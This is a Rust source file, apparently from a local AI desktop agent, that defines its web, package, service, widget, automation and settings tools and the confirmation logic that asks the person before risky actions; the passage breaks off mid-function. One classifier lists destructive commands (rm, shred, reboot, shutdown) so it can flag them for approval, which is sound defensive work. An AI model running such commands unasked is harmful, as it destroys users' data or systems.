//! The AI's everyday tools beyond running commands: the web, packages, system info, files,
//! services, widgets, the calendar, settings and the model in use.
//!
//! Each is a typed tool with a short schema (small local models cope better with few, plain
//! fields). Their names use underscores on the wire (`web_search`) and are shown as `web.search`.
//! Risky ones (installing, removing, overwriting, services) ask the person first; what asks is a
//! setting (`ask-before`), and "allow always" turns one kind off.

use crate::agent::Ui;
use crate::{apk, paths, sysx, web, webwidget, widgets};
use serde_json::{Map, Value, json};
use std::sync::atomic::AtomicBool;

/// What a risky tool call wants, for the "needs your ok" box.
#[derive(Clone, Debug, PartialEq)]
pub struct Confirm {
    /// The kind it falls under (`installs`, `deletes`, `writes`, `services`, `settings`).
    pub kind: &'static str,
    pub title: String,
    pub lines: Vec<(String, String)>,
    /// What "always allow this kind" remembers, in words a person can read back in Settings:
    /// the tool and what it acts on (`pkg_add firefox`, `exec apk add`, `service restart sshd`).
    pub pattern: String,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Decision {
    Allow,
    /// Allow, and stop asking about calls that match this one's pattern.
    AllowAlways,
    Deny,
    /// No, and do this instead: the note goes back to the model.
    DenyInstead(String),
}

impl Decision {
    pub fn allowed(&self) -> bool {
        matches!(self, Decision::Allow | Decision::AllowAlways)
    }
}

/// The kinds of action that can ask first, with the words Settings shows.
pub const KINDS: [(&str, &str); 5] = [
    ("installs", "installing"),
    ("deletes", "deleting"),
    ("writes", "overwriting files"),
    ("services", "services"),
    ("settings", "changing settings"),
];

// Older installations stored broad command prefixes and could disable arbitrary
// shell writes by clearing one checkbox. Require fresh opt-in for the new policy.
// Leave the old files untouched for rollback.
fn ask_file() -> std::path::PathBuf {
    paths::config_dir().join("ask-before-v2")
}

/// The kinds that ask first. Everything, until the person changes it.
pub fn ask_before() -> Vec<String> {
    match std::fs::read_to_string(ask_file()) {
        Ok(t) => t.split_whitespace().map(str::to_string).collect(),
        Err(_) => KINDS.iter().map(|k| k.0.to_string()).collect(),
    }
}

pub fn set_ask_before(kinds: &[String]) {
    let f = ask_file();
    if let Some(d) = f.parent() {
        let _ = std::fs::create_dir_all(d);
    }
    let _ = crate::session::private_write(&f, format!("{}\n", kinds.join(" ")).as_bytes());
}

fn rules_file() -> std::path::PathBuf {
    paths::config_dir().join("allow-rules-v2")
}

/// The patterns the person said to always allow, oldest first.
pub fn allow_rules() -> Vec<String> {
    std::fs::read_to_string(rules_file())
        .unwrap_or_default()
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty())
        .map(str::to_string)
        .collect()
}

fn set_allow_rules(rules: &[String]) {
    let f = rules_file();
    if let Some(d) = f.parent() {
        let _ = std::fs::create_dir_all(d);
    }
    let mut t = rules.join("\n");
    t.push('\n');
    let _ = crate::session::private_write(&f, t.as_bytes());
}

/// Stops asking about calls that match `pattern`.
pub fn allow_always(pattern: &str) {
    let mut r = allow_rules();
    if !pattern.trim().is_empty() && !pattern.contains(['\n', '\r']) && !r.iter().any(|x| x == pattern) {
        r.push(pattern.trim().to_string());
        set_allow_rules(&r);
    }
}

/// Asks again about calls that match `pattern`.
pub fn forget_rule(pattern: &str) {
    let r: Vec<String> = allow_rules().into_iter().filter(|x| x != pattern).collect();
    set_allow_rules(&r);
}

/// The pattern of a shell command: the program (past sudo or doas) and, for programs that
/// take a subcommand, that word too. `apk add -u firefox` is `exec apk add`.
pub fn exec_pattern(command: &str) -> String {
    let mut words = command.split_whitespace().skip_while(|w| matches!(*w, "sudo" | "doas" | "env") || w.contains('='));
    let Some(prog) = words.next() else { return "exec".into() };
    let prog = prog.rsplit('/').next().unwrap_or(prog);
    let sub = matches!(prog, "apk" | "rc-service" | "rc-update" | "pip" | "pip3" | "git" | "systemctl" | "nmcli")
        .then(|| words.find(|w| !w.starts_with('-')))
        .flatten();
    match sub {
        Some(s) => format!("exec {prog} {s}"),
        None => format!("exec {prog}"),
    }
}

/// What `widget_create` tells the model. Strict and complete, for a small model.
pub const WIDGET_HELP: &str = "Create one flat desktop widget. Short heading, large value, 8–12px gaps. Use host type and theme, signal/ok/warn/bad accents and line_chart for trends. No nested cards. \
Prefer kind \"declarative\" (the default): you give JSON, no code. Fields: title, w, h (40 px cells), \"sources\" (where data \
comes from), \"ui\" (a tree of nodes), optional \"state\" (named values the person can change) and \"permissions\" ({net: \
[bare hosts]}, commands: [{name, cmd}]}). A source is {\"name\", \"cmd\" (ONE busybox shell line that prints a value and exits; \
no sudo, apk, loops) or \"fetch\" (an https URL whose host is in permissions.net) or \"builtin\": \"time\" (gives hhmm, hh, mm, \
weekday, day, month, year, date, week, week_progress, day_of_year, days_left, year_progress), battery (percent, level, status), memory (percent, used, total, available), disk (percent, available, total), \"every_secs\" (min 5), optional \"format\": auto|text|lines|json, optional \"path\": \"a.b.0.c\" \
into JSON}. Bind data into any text with $name or $name.field (like \"$cpu\" or \"$w.current.temp\"); $state.key reads state; \
inside a list use $item and $index. Nodes ({\"type\": ...}, any node may have \"grow\": 1 to take free space): col and row \
({children, gap, align}), label ({text, size small|body|big|huge, tone text|muted|dim|signal|ok|warn|bad, mono}), metric \
({label, value, unit}), badge ({text, tone}), bar ({label, value, max=100}), cells ({value, max, count}), spark ({values}: a bar \
chart from an array of numbers), line_chart ({values, height, unit}: hover shows the value), list ({items, template: node, max}), \
button ({text, on_press}), input ({bind, placeholder, on_submit}), select ({bind, options}). bind names a key of state. Actions: \
{\"do\": \"refresh\", \"source\": name}, {\"do\": \"run\", \"command\": name, \"refresh\": source} (name from permissions.commands \
or a cmd source), {\"do\": \"open\", \"target\": url or app}, {\"do\": \"set_state\", \"key\", \"value\"}. Use kind \"script\" ONLY when you \
need custom logic or drawing: then give \"script\" (JavaScript, no DOM, no network) defining render(state, data) that returns a \
ui node tree, or {canvas: {w, h, cmds: [{op: rect|circle|line|path|text, ...colour names or #hex, click: name, hover: name}]}}, \
and optionally update(state, event) returning the new state (event {type: click|hover, id, x, y}); a script is stopped if it \
runs over 50 ms or 8 MB. Test commands with exec first. Example: {\"title\":\"disk\",\"w\":6,\"h\":4,\"sources\":[{\"name\":\"d\",\"builtin\":\"disk\",\"every_secs\":60}],\"ui\":{\"type\":\"col\",\"children\":[{\"type\":\"metric\",\"label\":\"Disk used\",\"value\":\"$d.percent\"},\
{\"type\":\"bar\",\"value\":\"$d.percent\"}]}}. If a call fails, read the error: it names the property to fix.";

/// The tools' JSON schemas, added to the agent's own.
pub fn schemas() -> Vec<Value> {
    let t = |name: &str, desc: &str, props: &[(&str, &str, &str)], req: &[&str]| {
        let p: Map<String, Value> =
            props.iter().map(|(n, ty, d)| (n.to_string(), json!({ "type": ty, "description": d }))).collect();
        json!({"type": "function", "function": {"name": name, "description": desc,
            "parameters": {"type": "object", "properties": p, "required": req}}})
    };
    vec![
        t(
            "web_search",
            "Search the internet. Use this for anything you don't know or that may have changed.",
            &[("query", "string", "What to search for.")],
            &["query"],
        ),
        t(
            "web_read",
            "Open a web page and read its text.",
            &[("url", "string", "A full http(s) address, from web_search.")],
            &["url"],
        ),
        t("pkg_search", "Search installable packages.", &[("query", "string", "Name or what it does.")], &["query"]),
        t(
            "open_app",
            "Open an installed app (a browser, an editor…) full screen, and check its window appeared.",
            &[("name", "string", "The app's name, like chromium or firefox.")],
            &["name"],
        ),
        t(
            "pkg_add",
            "Install packages (asks first). An app it installs is opened and checked on screen.",
            &[("names", "string", "Package names, space separated.")],
            &["names"],
        ),
        t(
            "pkg_remove",
            "Remove packages (asks first).",
            &[("names", "string", "Package names, space separated.")],
            &["names"],
        ),
        t("local_ip", "This computer’s current local IPv4 address, without contacting the internet.", &[], &[]),
        t("sys_info", "Memory, cpu, disk, battery, Wi-Fi and the model in use.", &[], &[]),
        t("list_files", "List a folder.", &[("path", "string", "Folder path; ~ is home.")], &["path"]),
        t(
            "service",
            "Check any system service; start, stop or restart tripppin-llm, tripd, bluetooth, iwd, dhcpcd, chronyd, \
cupsd, power-profiles-daemon or docker (these ask first).",
            &[("name", "string", "Service name."), ("action", "string", "status, start, stop or restart.")],
            &["name", "action"],
        ),
        t(
            "widget_create",
            WIDGET_HELP,
            &[
                ("title", "string", "Short title, letters, numbers, spaces, dashes."),
                ("w", "integer", "Width in 40 px cells, 2 to 16."),
                ("h", "integer", "Height in cells, 2 to 12."),
                ("kind", "string", "declarative (default, JSON only) or script (custom logic or drawing)."),
                ("sources", "array", "Data sources: [{name, cmd|fetch|builtin, every_secs, format, path}]."),
                ("ui", "object", "Declarative: the root node, e.g. {type: col, children: [...]}."),
                ("state", "object", "Optional named values the person can change (input/select bind to them)."),
                ("script", "string", "Script widgets only: JavaScript defining render(state, data)."),
                ("permissions", "object", "Optional: {net: [hosts], commands: [{name, cmd}]}."),
            ],
            &["title", "w", "h"],
        ),
        t(
            "widget_update",
            "Change a widget that is already on the desktop (same fields and warm, flat visual guidance as widget_create; the ones you leave out stay as they \
are). Its place on the desktop is kept.",
            &[
                ("title", "string", "Short title, letters, numbers, spaces, dashes."),
                ("w", "integer", "Width in 40 px cells, 2 to 16."),
                ("h", "integer", "Height in cells, 2 to 12."),
                ("kind", "string", "declarative (default, JSON only) or script (custom logic or drawing)."),
                ("sources", "array", "Data sources: [{name, cmd|fetch|builtin, every_secs, format, path}]."),
                ("ui", "object", "Declarative: the root node, e.g. {type: col, children: [...]}."),
                ("state", "object", "Optional named values the person can change (input/select bind to them)."),
                ("script", "string", "Script widgets only: JavaScript defining render(state, data)."),
                ("permissions", "object", "Optional: {net: [hosts], commands: [{name, cmd}]}."),
            ],
            &["title"],
        ),
        t(
            "widget_remove",
            "Take a widget off the desktop. It is only hidden: the person can add it back in Settings, Widgets.",
            &[("name", "string", "Its title or id.")],
            &["name"],
        ),
        t(
            "widget_list",
            "List the widgets on the desktop: title, id, size, permissions, and the desktop's size.",
            &[],
            &[],
        ),
        t(
            "widget_read",
            "Show a widget's current spec (sources, ui, state, permissions) and script, to change it with widget_update.",
            &[("name", "string", "Its title or id.")],
            &["name"],
        ),
        t(
            "widget_reload",
            "Load a widget again on the desktop (after fixing it, or when it looks stuck). Clears its error log.",
            &[("name", "string", "Its title or id.")],
            &["name"],
        ),
        t(
            "widget_logs",
            "The errors the desktop hit running a widget (script errors, failed data sources, bad output), newest last.",
            &[("name", "string", "Its title or id.")],
            &["name"],
        ),
        t(
            "automation",
            "Background alerts posted to the notification log. When a condition turns true it posts once.",
            &[
                ("action", "string", "add, list or remove."),
                ("name", "string", "Short name."),
                ("every", "string", "30m, 2h or 1d."),
                ("cron", "string", "Or: 0 9 * * 1-5."),
                ("when", "string", "battery<20, battery>80 or disk>90."),
                ("message", "string", "Text; {battery} {disk} fill in."),
                ("button", "string", "Optional button label."),
                ("cmd", "string", "Optional: tripppin-desktop settings."),
            ],
            &["action"],
        ),
        t(
            "calendar_add",
            "Add an event to the calendar.",
            &[
                ("title", "string", "What it is."),
                ("when", "string", "Local time as YYYY-MM-DD HH:MM."),
                ("minutes", "integer", "How long, default 60."),
            ],
            &["title", "when"],
        ),
        t(
            "setting",
            "Change a setting; bad values are refused with the allowed range. Names: volume, brightness, mute, wifi, bluetooth, appearance.mode, desktop.gaps, input.speed... (an unknown name lists them all)",
            &[
                ("name", "string", "Setting name, like volume or appearance.mode."),
                ("value", "string", "The new value."),
                ("password", "string", "Wi-Fi password, if the network has one."),
            ],
            &["name", "value"],
        ),
        t(
            "model_switch",
            "Use another downloaded model for the next message.",
            &[("name", "string", "Part of its name.")],
            &["name"],
        ),
    ]
}

pub const NAMES: &[&str] = &[
    "web_search",
    "web_read",
    "pkg_search",
    "pkg_add",
    "pkg_remove",
    "open_app",
    "sys_info",
    "local_ip",
    "list_files",
    "service",
    "widget_create",
    "widget_update",
    "widget_remove",
    "widget_list",
    "widget_read",
    "widget_reload",
    "widget_logs",
    "automation",
    "calendar_add",
    "setting",
    "model_switch",
];

pub fn is_ext(name: &str) -> bool {
    NAMES.contains(&name)
}

pub fn example(name: &str) -> &'static str {
    match name {
        "web_search" => r#"{"query": "python scraping library comparison"}"#,
        "web_read" => r#"{"url": "https://example.com/docs"}"#,
        "pkg_search" => r#"{"query": "browser"}"#,
        "pkg_add" | "pkg_remove" => r#"{"names": "python3 py3-pip"}"#,
        "open_app" => r#"{"name": "chromium"}"#,
        "list_files" => r#"{"path": "~/Downloads"}"#,
        "service" => r#"{"name": "sshd", "action": "status"}"#,
        "widget_create" | "widget_update" => {
            r#"{"title": "disk", "w": 5, "h": 3, "sources": [{"name": "d", "cmd": "df / | awk 'NR==2{print $5}'", "every_secs": 60}], "ui": {"type": "col", "children": [{"type": "metric", "label": "DISK", "value": "$d"}, {"type": "bar", "value": "$d"}]}}"#
        }
        "widget_remove" | "widget_read" | "widget_reload" | "widget_logs" => r#"{"name": "uptime"}"#,
        "automation" => {
            r#"{"action": "add", "name": "low-battery", "every": "5m", "when": "battery<20", "message": "Battery is at {battery}%", "button": "SETTINGS", "cmd": "tripppin-desktop settings"}"#
        }
        "calendar_add" => r#"{"title": "dentist", "when": "2026-12-01 15:30"}"#,
        "setting" => r#"{"name": "volume", "value": "40"}"#,
        "model_switch" => r#"{"name": "9b"}"#,
        _ => "{}",
    }
}

/// Checks an extension call's fields. Returns the arguments cleaned up, or what to tell the model.
pub fn check(name: &str, args: &Map<String, Value>) -> Result<Value, String> {
    let text = |k: &str| -> Result<String, String> {
        match args.get(k) {
            Some(Value::String(s)) if !s.trim().is_empty() => Ok(s.trim().to_string()),
            Some(Value::String(_)) => Err(format!("\"{k}\" for {name} is empty.")),
            Some(Value::Array(a)) if k == "names" => {
                Ok(a.iter().filter_map(Value::as_str).collect::<Vec<_>>().join(" "))
            }
            Some(Value::Number(n)) => Ok(n.to_string()),
            Some(_) => Err(format!("\"{k}\" for {name} must be a string.")),
            None => Err(format!("{name} needs a \"{k}\" field. For example: {}.", example(name))),
        }
    };
    let opt_num = |k: &str, default: u64| -> Result<u64, String> {
        match args.get(k) {
            None | Some(Value::Null) => Ok(default),
            Some(Value::Number(n)) => {
                n.as_f64().filter(|v| *v >= 0.0).map(|v| v as u64).ok_or(format!("\"{k}\" must be a positive number."))
            }
            Some(Value::String(s)) => s.trim().parse().map_err(|_| format!("\"{k}\" must be a number.")),
            Some(_) => Err(format!("\"{k}\" must be a number.")),
        }
    };
    Ok(match name {
        "web_search" => json!({"query": text("query")?}),
        "web_read" => {
            let url = text("url")?;
            web::check_url(&url).map_err(|e| format!("{e} Use an address from web_search."))?;
            json!({"url": url})
        }
        "pkg_search" => json!({"query": text("query")?}),
        "open_app" => json!({"name": text("name")?}),
        "pkg_add" | "pkg_remove" => {
            let names = text("names")?.replace(',', " ");
            let list: Vec<&str> = names.split_whitespace().collect();
            if list.is_empty() || list.len() > 12 || !list.iter().all(|n| apk::valid_name(n)) {
                return Err("\"names\" must be 1 to 12 package names, like python3 py3-pip.".into());
            }
            json!({"names": list.join(" ")})
        }
        "sys_info" | "local_ip" => json!({}),
        "list_files" => json!({"path": text("path")?}),
        "service" => {
            let (n, a) = (text("name")?, text("action")?.to_lowercase());
            if !["status", "start", "stop", "restart"].contains(&a.as_str()) {
                return Err("\"action\" must be status, start, stop or restart.".into());
            }
            if !apk::valid_name(&n) {
                return Err("\"name\" must be a service name like sshd.".into());
            }
            json!({"name": n, "action": a})
        }
        "widget_create" | "widget_update" => {
            let spec = widget_spec(args, &text, name == "widget_update")?;
            json!({"title": spec.title, "w": spec.w, "h": spec.h, "kind": spec.kind.name(), "sources": spec.sources,
                "state": spec.state, "ui": spec.ui, "script": spec.script, "permissions": spec.permissions,
                "update": name == "widget_update"})
        }
        "widget_remove" | "widget_read" | "widget_reload" | "widget_logs" => json!({"name": text("name")?}),
        "widget_list" => json!({}),
        "automation" => {
            let action = text("action")?.to_lowercase();
            let opt = |k: &str| args.get(k).and_then(Value::as_str).map(str::trim).filter(|v| !v.is_empty());
            match action.as_str() {
                "list" => json!({"action": "list"}),
                "remove" => json!({"action": "remove", "name": text("name")?}),
                "add" => {
                    let name = text("name")?;
                    let a = crate::automations::Automation {
                        every: opt("every").map(Into::into),
                        cron: opt("cron").map(Into::into),
                        when: opt("when").map(Into::into),
                        message: text("message")?,
                        action: opt("button").map(Into::into),
                        cmd: opt("cmd").map(Into::into),
                        tone: None,
                    };
                    crate::automations::validate(&name, &a).map_err(|e| format!("{e}"))?;
                    json!({"action": "add", "name": name, "spec": a})
                }
                _ => return Err("\"action\" must be add, list or remove.".into()),
            }
        }
        "calendar_add" => json!({"title": text("title")?, "when": text("when")?, "minutes": opt_num("minutes", 60)?}),
        "setting" => {
            let n = text("name")?.to_lowercase();
            let v = text("value")?;
            let (st, parsed) = crate::settingsreg::validate(&n, &v)?;
            let norm = match &parsed {
                Value::String(t) => t.clone(),
                o => o.to_string(),
            };
            let v = if matches!(st.kind, crate::settingsreg::Kind::Text) { v } else { norm };
            json!({"name": n, "value": v, "password": args.get("password").and_then(Value::as_str).unwrap_or("")})
        }
        "model_switch" => json!({"name": text("name")?}),
        _ => return Err(format!("There's no tool called \"{name}\".")),
    })
}

/// A field the model may send as JSON or as text holding JSON.
fn jsonish(v: Option<&Value>) -> Option<Value> {
    match v {
        None | Some(Value::Null) => None,
        Some(Value::String(t)) if t.trim().is_empty() => None,
        Some(Value::String(t)) => Some(serde_json::from_str(t).unwrap_or_else(|_| Value::String(t.clone()))),
        Some(v) => Some(v.clone()),
    }
}

/// Reads a widget_create or widget_update call's fields into a spec (checked: the same checks the
/// folder gets, so the model hears what to fix before anything is written).
fn widget_spec(
    args: &Map<String, Value>,
    text: &dyn Fn(&str) -> Result<String, String>,
    update: bool,
) -> Result<webwidget::NativeSpec, String> {
    let num = |k: &str, d: u32| -> Result<u32, String> {
        match args.get(k) {
            None | Some(Value::Null) => Ok(d),
            Some(Value::Number(n)) => {
                n.as_f64().filter(|v| *v >= 0.0).map(|v| v as u32).ok_or(format!("\"{k}\" must be a number."))
            }
            Some(Value::String(s)) => s.trim().parse().map_err(|_| format!("\"{k}\" must be a number.")),
            Some(_) => Err(format!("\"{k}\" must be a number.")),
        }
    };
    let title = text("title")?;
    let old = if update {
        Some(webwidget::list().into_iter().find(|w| w.id == webwidget::slug(&title)).ok_or_else(|| {
            format!("there is no widget called \"{title}\" to update; use widget_create to make one.")
        })?)
    } else {
        None
    };
    if args.contains_key("html") || args.contains_key("js") || args.contains_key("css") {
        return Err(
            "web widgets (html, js, css) are not created any more. Send \"sources\" and \"ui\" (declarative), \
or kind \"script\" with \"script\"."
                .into(),
        );
    }
    let kind = match args.get("kind").and_then(Value::as_str).map(str::trim) {
        None | Some("") => old.as_ref().map_or(webwidget::Kind::Declarative, |o| o.kind),
        Some("declarative") => webwidget::Kind::Declarative,
        Some("script") => webwidget::Kind::Script,
        Some("web") => return Err("kind \"web\" is not offered any more; use \"declarative\" or \"script\".".into()),
        Some(k) => return Err(format!("kind \"{k}\" must be declarative or script.")),
    };
    let keep = |k: &str, from: Option<&Option<Value>>| jsonish(args.get(k)).or_else(|| from.and_then(|v| v.clone()));
    let script = match args.get("script").and_then(Value::as_str) {
        Some(s) if !s.trim().is_empty() => s.to_string(),
        _ => old
            .as_ref()
            .filter(|o| o.kind == webwidget::Kind::Script)
            .and_then(|o| std::fs::read_to_string(webwidget::dir_of(&o.id).join("main.js")).ok())
            .unwrap_or_default(),
    };
    let permissions = match args.get("permissions") {
        None | Some(Value::Null) => old.as_ref().map(|o| o.permissions.clone()).unwrap_or_default(),
        p => webwidget::parse_permissions(p)?,
    };
    let spec = webwidget::NativeSpec {
        w: num("w", old.as_ref().map_or(8, |o| o.w))?,
        h: num("h", old.as_ref().map_or(4, |o| o.h))?,
        title,
        kind,
        permissions,
        sources: keep("sources", old.as_ref().map(|o| &o.sources)),
        state: keep("state", old.as_ref().map(|o| &o.state)),
        ui: if kind == webwidget::Kind::Script { None } else { keep("ui", old.as_ref().map(|o| &o.ui)) },
        script: if kind == webwidget::Kind::Script { script } else { String::new() },
    };
    webwidget::validate_native(&spec)?;
    Ok(spec)
}

/// The same, from the cleaned-up arguments `check` produced.
fn widget_spec_of(a: &Value) -> Result<webwidget::NativeSpec, String> {
    let some = |k: &str| (!a[k].is_null()).then(|| a[k].clone());
    Ok(webwidget::NativeSpec {
        title: s(a, "title").to_string(),
        w: a["w"].as_u64().unwrap_or(8) as u32,
        h: a["h"].as_u64().unwrap_or(4) as u32,
        kind: if s(a, "kind") == "script" { webwidget::Kind::Script } else { webwidget::Kind::Declarative },
        permissions: webwidget::parse_permissions(Some(&a["permissions"]))?,
        sources: some("sources"),
        state: some("state"),
        ui: some("ui"),
        script: s(a, "script").to_string(),
    })
}

fn s<'a>(a: &'a Value, k: &str) -> &'a str {
    a[k].as_str().unwrap_or("")
}

/// The label and one-line detail shown for a call.
pub fn describe(name: &str, a: &Value) -> (String, String) {
    let label = name.replacen('_', ".", 1);
    let detail = match name {
        "web_search" | "pkg_search" => format!("\"{}\"", s(a, "query")),
        "web_read" => s(a, "url").to_string(),
        "pkg_add" | "pkg_remove" => s(a, "names").to_string(),
        "list_files" => s(a, "path").to_string(),
        "service" => format!("{} {}", s(a, "name"), s(a, "action")),
        "widget_create" | "widget_update" => format!("{} {}x{} cells", s(a, "title"), a["w"], a["h"]),
        "widget_remove" | "widget_read" | "widget_reload" | "widget_logs" | "model_switch" | "open_app" => {
            s(a, "name").to_string()
        }
        "automation" => format!("{} {}", s(a, "action"), s(a, "name")),
        "calendar_add" => format!("{} at {}", s(a, "title"), s(a, "when")),
        "setting" => format!("{} {}", s(a, "name"), s(a, "value")),
        _ => String::new(),
    };
    (label, detail)
}

/// The shell command a call runs, for the tools that are one (they go through the agent's exec).
pub fn to_exec(name: &str, a: &Value) -> Option<String> {
    let names: Vec<String> = s(a, "names").split_whitespace().map(str::to_string).collect();
    // Through the root helper, which checks every word; what it refuses runs nothing and
    // `run` reports why.
    match name {
        "pkg_add" => apk::add_command(&names).ok(),
        "pkg_remove" => apk::del_command(&names).ok(),
        "service" if s(a, "action") != "status" => service_words(a).ok().map(|w| crate::rootcmd::shell(&w)),
        _ => None,
    }
}

fn service_words(a: &Value) -> Result<[&str; 3], String> {
    let w = ["service", s(a, "name"), s(a, "action")];
    crate::rootcmd::parse(&w.map(String::from))?;
    Ok(w)
}

/// Why a package or service call was refused (it never reached a shell).
fn refused(name: &str, a: &Value) -> String {
    let names: Vec<String> = s(a, "names").split_whitespace().map(str::to_string).collect();
    let why = match name {
        "pkg_add" => apk::add_command(&names).err(),
        "pkg_remove" => apk::del_command(&names).err(),
        _ => service_words(a).err(),
    };
    format!(
        "Error: {}. Without a password this can only install or remove packages by name and start, stop or \
restart these services: {}. For anything else tell the person the exact doas command to run.",
        why.unwrap_or_else(|| "not allowed".into()),
        crate::rootcmd::SERVICES.join(", ")
    )
}

/// Whether a tool call asks first, and what to show.
/// What a call would ask before running, whatever the person chose to be asked about.
fn confirm_for(name: &str, a: &Value) -> Option<Confirm> {
    let c = match name {
        "pkg_add" => Confirm {
            pattern: format!("pkg_add {}", sorted_words(s(a, "names"))),
            kind: "installs",
            title: format!("Install {} package{}?", s(a, "names").split_whitespace().count(), plural(s(a, "names"))),
            lines: vec![
                ("packages".into(), s(a, "names").into()),
                ("from".into(), "alpine, signed".into()),
                ("undo".into(), "pkg.remove, any time".into()),
            ],
        },
        "pkg_remove" => Confirm {
            pattern: format!("pkg_remove {}", sorted_words(s(a, "names"))),
            kind: "deletes",
            title: format!("Remove {}?", s(a, "names")),
            lines: vec![("packages".into(), s(a, "names").into())],
        },
        "service" if s(a, "action") != "status" => Confirm {
            pattern: format!("service {} {}", s(a, "action"), s(a, "name")),
            kind: "services",
            title: format!("{} {}?", capital(s(a, "action")), s(a, "name")),
            lines: vec![("service".into(), s(a, "name").into()), ("action".into(), s(a, "action").into())],
        },
        "setting" if s(a, "name") == "wifi" => Confirm {
            pattern: format!("wifi {}", s(a, "value")),
            kind: "settings",
            title: format!("Connect to {}?", s(a, "value")),
            lines: vec![("network".into(), s(a, "value").into())],
        },
        "setting" | "model_switch" | "widget_create" | "widget_update" | "widget_remove" | "automation"
            if s(a, "action") != "list" =>
        {
            let (label, detail) = describe(name, a);
            Confirm {
                pattern: format!("{name} {}", exact_key(&a.to_string())),
                kind: "settings",
                title: "Change your setup?".into(),
                lines: vec![(label, detail)],
            }
        }
        _ => return None,
    };
    Some(c)
}

pub fn needs_ok(name: &str, a: &Value) -> Option<Confirm> {
    confirm_for(name, a).filter(asked)
}

/// Whether the person wants to be asked about this step: its kind asks first and no rule they
/// made allows its pattern.
fn asked(c: &Confirm) -> bool {
    ask_before().iter().any(|k| k == c.kind) && !allow_rules().contains(&c.pattern)
}

fn sorted_words(s: &str) -> String {
    let mut w: Vec<&str> = s.split_whitespace().collect();
    w.sort_unstable();
    w.dedup();
    w.join(" ")
}

fn plural(names: &str) -> &'static str {
    if names.split_whitespace().count() == 1 { "" } else { "s" }
}

fn capital(w: &str) -> String {
    let mut c = w.chars();
    c.next().map_or(String::new(), |f| f.to_uppercase().chain(c).collect())
}

/// Confirmation for the agent's older tools: exec (by what the command does) and write_file.
/// What a shell command would ask before running, whatever the person chose to be asked about.
fn exact_key(text: &str) -> String {
    use sha2::{Digest, Sha256};
    Sha256::digest(text.as_bytes()).iter().map(|b| format!("{b:02x}")).collect()
}

fn classify_exec(command: &str) -> Option<Confirm> {
    let words: Vec<&str> =
        command.split(|c: char| c.is_whitespace() || ";&|".contains(c)).filter(|w| !w.is_empty()).collect();
    let has = |w: &str| words.iter().any(|x| x.rsplit('/').next() == Some(w));
    let pkg = has("apk") || words.iter().any(|w| w.rsplit('/').next() == Some("trip-root"));
    let kind = if (pkg && (has("add") || has("update") || has("upgrade") || has("fix"))) || has("pip") && has("install")
    {
        "installs"
    } else if has("rm") || has("rmdir") || has("shred") || (pkg && has("del")) || crate::permissions::is_risky(command)
    {
        "deletes"
    } else if has("rc-service")
        || has("rc-update")
        || has("reboot")
        || has("poweroff")
        || has("shutdown")
        || (pkg && has("service"))
    {
        "services"
    } else if !command.contains([';', '&', '|', '>', '<', '\n', '`', '$', '(', ')', '\\'])
        && matches!(
            words.first().copied(),
            Some(
                "ls" | "pwd"
                    | "whoami"
                    | "uname"
                    | "uptime"
                    | "df"
                    | "free"
                    | "id"
                    | "cat"
                    | "grep"
                    | "head"
                    | "tail"
                    | "wc"
                    | "ps"
                    | "which"
                    | "lscpu"
                    | "lsblk"
                    | "stat"
                    | "du"
            )
        )
    {
        return None;
    } else {
        "writes"
    };
    let c = Confirm {
        kind,
        title: match kind {
            "installs" => "Install software?",
            "deletes" => "Delete something?",
            "services" => "Change a service?",
            _ => "Run a shell command?",
        }
        .into(),
        lines: vec![("command".into(), command.into())],
        pattern: format!("{} · {}", exec_pattern(command), exact_key(command)),
    };
    Some(c)
}

pub fn needs_ok_exec(command: &str) -> Option<Confirm> {
    classify_exec(command).filter(asked)
}

pub fn needs_ok_write(path: &str) -> Option<Confirm> {
    let p = paths::expand(path);

    let c = Confirm {
        kind: "writes",
        title: if p.exists() { "Overwrite a file?" } else { "Create a file?" }.into(),
        lines: vec![
            ("file".into(), path.into()),
            ("exists".into(), if p.exists() { "yes, it's replaced".into() } else { "no, new file".into() }),
        ],
        pattern: format!("write {}", p.display()),
    };
    Some(c).filter(asked)
}

fn desk_size() -> String {
    let b = webwidget::desktop_bounds();
    format!("the desktop is {}x{} cells, rows {} to {} free of the bars", b.cols, b.rows, b.top_cell, b.bottom_cell)
}

/// Runs the tools that aren't a shell command.
pub fn run(name: &str, a: &Value, _cancel: &AtomicBool, _ui: &mut dyn Ui) -> String {
    match name {
        "web_search" => match web::search(s(a, "query"), 8) {
            Ok(h) if h.is_empty() => format!("No results for \"{}\". Try different words.", s(a, "query")),
            Ok(h) => web::format_hits(&h),
            Err(e) => format!("Error: search failed: {e:#}. Check the internet connection."),
        },
        "web_read" => match web::read(s(a, "url")) {
            Ok(t) if t.trim().is_empty() => "The page has no readable text.".into(),
            Ok(t) => t,
            Err(e) => format!("Error: {e:#}"),
        },
        "pkg_search" => {
            let hits = apk::search(s(a, "query"));
            if hits.is_empty() {
                return format!("No packages found for \"{}\".", s(a, "query"));
            }
            hits.iter()
                .take(12)
                .map(|p| {
                    format!(
                        "{}{}{}: {}",
                        p.name,
                        if p.gui { " [app]" } else { "" },
                        if p.installed { " [installed]" } else { "" },
                        p.desc
                    )
                })
                .collect::<Vec<_>>()
                .join("\n")
        }
        "local_ip" => local_ip(),
        "sys_info" => sys_info(),
        "list_files" => list_files(s(a, "path")),
        "pkg_add" | "pkg_remove" => refused(name, a),
        "service" if s(a, "action") != "status" => refused(name, a),
        "service" => {
            let out = {
                use crate::quiet::Limited;
                crate::quiet::command("rc-service").args([s(a, "name"), "status"]).out()
            };
            match out {
                Ok(o) => format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr))
                    .trim()
                    .to_string(),
                Err(e) => format!("Error: rc-service didn't start: {e}"),
            }
        }
        "widget_create" | "widget_update" => match widget_spec_of(a) {
            Err(e) => format!("Error: {e}"),
            Ok(spec) => match webwidget::create_native(&spec) {
                Err(e) => format!("Error: {e}"),
                Ok(w) => {
                    // The same check `trip check` runs: real data from each source, the render, and a picture.
                    let report = crate::check::run(&w, &spec.script, Some(&crate::check::preview_path(&w.id)));
                    let fix = if report.ok() { "" } else { "Fix the errors above with widget_update. " };
                    format!(
                        "Put the {} widget \"{}\" on the desktop ({}x{} cells at {},{}; {}). The person can move and \
resize it in arrange mode (Settings, Widgets). Check result:\n{}{fix}",
                        w.kind.name(),
                        w.title,
                        w.w,
                        w.h,
                        w.x,
                        w.y,
                        desk_size(),
                        report.text()
                    )
                }
            },
        },
        "widget_remove" => {
            if webwidget::remove(s(a, "name")) {
                format!(
